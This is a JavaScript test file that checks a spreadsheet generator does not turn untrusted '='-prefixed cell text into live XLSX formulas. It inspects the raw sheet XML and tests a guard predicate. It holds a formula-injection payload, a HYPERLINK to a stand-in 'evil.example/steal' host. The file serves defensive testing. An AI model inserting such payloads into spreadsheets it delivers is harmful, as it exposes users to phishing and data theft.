/**
 * D35 — 文件／表格生成與抽取 — XLSX formula-injection guard
 *
 * Card acceptance: 產物可開啟 / 表格數據正確 — and the card explicitly lists
 * "injection via cell/formula" as a review target.
 *
 * D35-F001 (found by this test, RED before fix):
 *   _createSpreadsheet() (tool-handlers/creative-tools.js) streams cell values
 *   straight into openpyxl. openpyxl (and Excel) treat ANY string whose first
 *   character is "=" as a LIVE FORMULA — it is serialised as an <f> node
 *   (verified: data_type 'f'). Cell content in this path originates from
 *   untrusted data (web pages, uploaded files, user paste), so a single
 *   "=HYPERLINK(...)"/DDE-style value becomes an executable formula inside the
 *   .xlsx that YOY delivers to the user. That is a delivered-artifact injection
 *   sink.
 *
 * These tests are deterministic: they actually run the real generator against a
 * real openpyxl and then inspect the produced package at the raw-XML level, so
 * the assertion is independent of any parser's opinion.
 */
const { describe, it, expect } = global;
const fs = require("fs");
const os = require("os");
const path = require("path");
const { execFileSync } = require("child_process");
const { unzipSync, strFromU8 } = require("fflate");

const { ToolExecutor } = require("../../tool-executor.js");

function resolvePythonWithOpenpyxl() {
  const candidates = [process.env.YOY_TEST_PYTHON, "python3", "/usr/bin/python3", "/opt/homebrew/bin/python3"].filter(
    Boolean,
  );
  for (const bin of candidates) {
    try {
      execFileSync(bin, ["-c", "import openpyxl"], { timeout: 120000, stdio: "ignore" });
      return bin;
    } catch (_) {
      /* try next */
    }
  }
  return null;
}

const PAYLOAD = '=HYPERLINK("http://evil.example/steal","YOY click me")';

describe("D35 spreadsheets never turn untrusted text into live formulas", () => {
  it("_createSpreadsheet emits no <f> formula node for a '='-leading cell value", async () => {
    const py = resolvePythonWithOpenpyxl();
    if (!py) {
      console.warn("[d35] openpyxl unavailable — skipping executable assertion");
      return;
    }

    const ex = Object.create(ToolExecutor.prototype);
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "d35-formula-"));
    ex._downloadsDir = () => tmpDir;
    ex._resolvePython = () => ({ bin: py, ok: true });
    ex._notifyFileSaved = async () => {};

    const out = path.join(tmpDir, "d35-probe.xlsx");
    const res = await ToolExecutor.prototype._createSpreadsheet.call(ex, {
      title: "D35 Formula Injection Probe",
      sheets: [
        {
          name: "Sheet1",
          headers: ["Payload", "Benign", "Number"],
          rows: [[PAYLOAD, "hello world", 42]],
        },
      ],
      output_path: out,
      dedup: false, // deterministic probe — must bypass the 2026-11-05 dedup gate
    });

    expect(res.success).toBe(true);
    expect(fs.existsSync(out)).toBe(true);

    const zip = unzipSync(new Uint8Array(fs.readFileSync(out)));
    const sheetXml = strFromU8(zip["xl/worksheets/sheet1.xml"]);

    // A live formula is serialised by openpyxl as an <f> node. Untrusted text
    // must never be able to produce one.
    expect(sheetXml, "untrusted cell text must not become a live formula").not.toMatch(/<f[ >/]/);
    // Non-regression: the original text must still be preserved (as a string).
    expect(sheetXml).toContain("HYPERLINK");
  });

  it("the guard predicate flags formula-like cell strings only", () => {
    const guard = require("../../runtime/sheet-cell-guard.js");
    expect(guard.isFormulaInjectionValue(PAYLOAD)).toBe(true);
    expect(guard.isFormulaInjectionValue("=SUM(A1:A9)")).toBe(true);
    expect(guard.isFormulaInjectionValue("hello")).toBe(false);
    expect(guard.isFormulaInjectionValue(" + not leading")).toBe(false);
    expect(guard.isFormulaInjectionValue(42)).toBe(false);
    expect(guard.isFormulaInjectionValue(null)).toBe(false);
  });
});
